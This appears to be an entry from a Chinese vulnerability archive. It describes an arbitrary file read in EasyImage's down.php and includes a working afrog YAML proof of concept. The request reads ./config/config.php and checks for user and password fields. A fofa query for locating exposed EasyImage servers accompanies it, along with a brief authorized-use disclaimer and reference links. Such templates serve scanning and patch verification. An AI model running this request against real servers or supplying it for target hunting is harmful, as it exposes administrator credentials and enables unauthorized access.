---
title: 'easyimage-download-anyread: EasyImage down.php 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: EasyImage
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/easyimage-download-anyread.yaml
biupoc_url: https://poc.biu.life/ti/6dPLqFV5D86Bl02rO0Xc78U3cQCx_uOIaqARgjC94x4yNkmO3ri7pPtZ665jghhva2dVOKhI9eV9kFMYP7uA-kc6nuiiMdRFTAUPyL1TusnJMqSlw1qY-SxRDeM
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/EasyImage-down.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/EasyImage%20down.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1717820.html
- https://cn-sec.com/archives/3240182.html
- https://docs.escape.tech/documentation/platform/vulnerabilities/easyimage_downphp_lfi/
- https://s4e.io/tools/easyimage-arbitrary-file-read
- https://www.saury.net/2425.html
---

# easyimage-download-anyread: EasyImage down.php 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6dPLqFV5D86Bl02rO0Xc78U3cQCx_uOIaqARgjC94x4yNkmO3ri7pPtZ665jghhva2dVOKhI9eV9kFMYP7uA-kc6nuiiMdRFTAUPyL1TusnJMqSlw1qY-SxRDeM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：EasyImage
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

EasyImage down.php 文件存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器任意文件fofa: app="EasyImage-简单图床"

## PoC

```yaml
id: easyimage-download-anyread

info:
  name: EasyImage down.php 任意文件读取漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    EasyImage down.php 文件存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器任意文件
    fofa: app="EasyImage-简单图床"
  tags: easyimage,fileread
  created: 2024/01/07

rules:
  r0:
    request:
      method: GET
      path: /application/down.php?dw=./config/config.php
    expression: response.status == 200 && response.body.bcontains(b"'user'") && response.body.bcontains(b"'password'") && response.body.bcontains(b"'mime'")
expression: r0()
```

独立文件：[`pocs/2025/2025_easyimage-download-anyread-easyimage-down-php-任意文件读取漏洞.yaml`](../../pocs/2025/2025_easyimage-download-anyread-easyimage-down-php-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/easyimage-download-anyread.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/EasyImage-down.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/EasyImage%20down.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1717820.html
- https://cn-sec.com/archives/3240182.html
- https://docs.escape.tech/documentation/platform/vulnerabilities/easyimage_downphp_lfi/
- https://s4e.io/tools/easyimage-arbitrary-file-read
- https://www.saury.net/2425.html
